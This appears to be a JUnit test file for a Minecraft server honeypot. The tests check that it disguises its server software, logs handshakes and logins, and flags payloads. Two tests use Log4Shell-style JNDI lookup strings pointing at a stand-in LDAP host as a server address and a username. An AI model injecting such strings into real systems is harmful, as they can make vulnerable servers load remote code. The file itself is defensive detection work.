package net.onelitefeather.lanius;

import net.kyori.adventure.text.serializer.plain.PlainTextComponentSerializer;
import net.minestom.server.MinecraftServer;
import net.minestom.server.network.packet.client.handshake.ClientHandshakePacket;
import net.minestom.server.network.packet.client.handshake.ClientHandshakePacket.Intent;
import net.minestom.server.network.packet.client.login.ClientLoginStartPacket;
import net.minestom.server.network.packet.client.status.StatusRequestPacket;
import net.minestom.server.network.packet.server.SendablePacket;
import net.minestom.server.network.packet.server.common.DisconnectPacket;
import net.minestom.server.network.packet.server.login.LoginDisconnectPacket;
import net.minestom.server.network.packet.server.status.ResponsePacket;
import net.minestom.testing.Env;
import net.minestom.testing.EnvTest;
import org.junit.jupiter.api.Test;

import java.nio.charset.StandardCharsets;
import java.util.UUID;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

@EnvTest
class HoneypotProtocolTest {

    private static final int CURRENT = MinecraftServer.PROTOCOL_VERSION;

    @Test
    void statusPingReturnsTheConfiguredMotdAndPlayerMaximum(Env env) {
        new HoneypotFixture(env);
        FakeConnection client = new FakeConnection("198.51.100.9");

        ping(env, client, CURRENT);

        String json = statusJson(client);
        assertTrue(json.contains("Welcome to our server"), json);
        assertTrue(json.contains("\"max\":20"), json);
        assertFalse(json.contains("Minestom"), "status must not name the server software: " + json);
        assertFalse(json.toLowerCase().contains("onelitefeather"), json);
    }

    @Test
    void handshakeIsRecordedWithIntentStatusAndProtocolVersion(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env);

        ping(env, new FakeConnection("198.51.100.9"), CURRENT);

        var handshake = fixture.records("handshake").get(0);
        assertEquals("status", handshake.getAttributes().get(Fields.INTENT));
        assertEquals((long) CURRENT, handshake.getAttributes().get(Fields.PROTOCOL_VERSION));
        assertEquals(1L, fixture.counter("lanius.handshakes", "intent", "status"));
    }

    @Test
    void statusRequestFromUnsupportedProtocolVersionIsStillAnswered(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env);
        FakeConnection client = new FakeConnection("198.51.100.9");

        ping(env, client, 999_999);

        assertTrue(statusJson(client).contains("Welcome to our server"));
        assertEquals(999_999L, fixture.records("handshake").get(0).getAttributes().get(Fields.PROTOCOL_VERSION));
    }

    @Test
    void loginFromUnsupportedProtocolVersionIsDisconnectedWithOutdatedMessage(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env);
        FakeConnection client = new FakeConnection("198.51.100.9");

        handshake(env, client, 999_999, "example.org", 25565, Intent.LOGIN);

        assertEquals(1, client.sent().size(), client.sent().toString());
        assertTrue(kickText(client).contains("Outdated client"), kickText(client));
        assertEquals("login", fixture.records("handshake").get(0).getAttributes().get(Fields.INTENT));
        assertEquals(999_999L, fixture.records("handshake").get(0).getAttributes().get(Fields.PROTOCOL_VERSION));
    }

    @Test
    void serverAddressIsTruncatedTo255Characters(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env);

        handshake(env, new FakeConnection("198.51.100.9"), CURRENT, "a".repeat(400), 25565, Intent.STATUS);

        String recorded = fixture.records("handshake").get(0).getAttributes().get(Fields.SERVER_ADDRESS);
        assertEquals(255, recorded.length());
    }

    @Test
    void lookupStringInServerAddressIsRecordedAsPayload(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env);

        handshake(env, new FakeConnection("198.51.100.9"), CURRENT, "${jndi:ldap://evil.example/x}", 25565, Intent.STATUS);

        var payload = fixture.records("payload").get(0);
        assertEquals("jndi", payload.getAttributes().get(Fields.PAYLOAD_KIND));
        assertEquals("server_address", payload.getAttributes().get(Fields.PAYLOAD_SOURCE));
        assertEquals(1L, fixture.counter("lanius.payloads", "source", "server_address"));
    }

    @Test
    void statusAndLoginAttemptsAreCountedSeparately(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env);

        ping(env, new FakeConnection("198.51.100.1"), CURRENT);
        handshake(env, new FakeConnection("198.51.100.2"), CURRENT, "example.org", 25565, Intent.LOGIN);

        assertEquals(1L, fixture.counter("lanius.handshakes", "intent", "status"));
        assertEquals(1L, fixture.counter("lanius.handshakes", "intent", "login"));
    }

    @Test
    void transferIntentIsCountedAsTransfer(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env);

        handshake(env, new FakeConnection("198.51.100.3"), CURRENT, "example.org", 25565, Intent.TRANSFER);

        assertEquals(1L, fixture.counter("lanius.handshakes", "intent", "transfer"));
    }

    @Test
    void invalidUsernameIsRefusedButTheAttemptAndItsPayloadAreRecorded(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env);
        FakeConnection client = new FakeConnection("198.51.100.4");
        handshake(env, client, CURRENT, "example.org", 25565, Intent.LOGIN);

        env.process().packetListener().processClientPacket(
                new ClientLoginStartPacket("${jndi:ldap://x}", UUID.nameUUIDFromBytes("jndi".getBytes(StandardCharsets.UTF_8))), client);

        assertTrue(kickText(client).contains("Invalid username"), kickText(client));
        assertEquals("${jndi:ldap://x}", fixture.records("login").get(0).getAttributes().get(Fields.USERNAME));
        assertEquals("username", fixture.records("payload").get(0).getAttributes().get(Fields.PAYLOAD_SOURCE));
    }

    private static void ping(Env env, FakeConnection client, int protocol) {
        handshake(env, client, protocol, "example.org", 25565, Intent.STATUS);
        // The server list ping event is async and must be dispatched from a virtual thread, as the socket reader does.
        runOnVirtualThread(() -> env.process().packetListener().processClientPacket(new StatusRequestPacket(), client));
    }

    private static void runOnVirtualThread(Runnable task) {
        Thread thread = Thread.ofVirtual().start(task);
        try {
            thread.join();
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
            throw new AssertionError(e);
        }
    }

    private static void handshake(Env env, FakeConnection client, int protocol, String host, int port, Intent intent) {
        env.process().packetListener().processClientPacket(
                new ClientHandshakePacket(protocol, host, port, intent), client);
    }

    private static String statusJson(FakeConnection client) {
        return client.sent().stream()
                .filter(p -> p instanceof ResponsePacket)
                .map(p -> ((ResponsePacket) p).jsonResponse())
                .findFirst()
                .orElseThrow(() -> new AssertionError("no status response sent: " + client.sent()));
    }

    private static String kickText(FakeConnection client) {
        SendablePacket last = client.sent().get(client.sent().size() - 1);
        if (last instanceof DisconnectPacket d) return PlainTextComponentSerializer.plainText().serialize(d.message());
        if (last instanceof LoginDisconnectPacket l) return PlainTextComponentSerializer.plainText().serialize(l.kickMessage());
        throw new AssertionError("last packet is not a disconnect: " + last);
    }
}
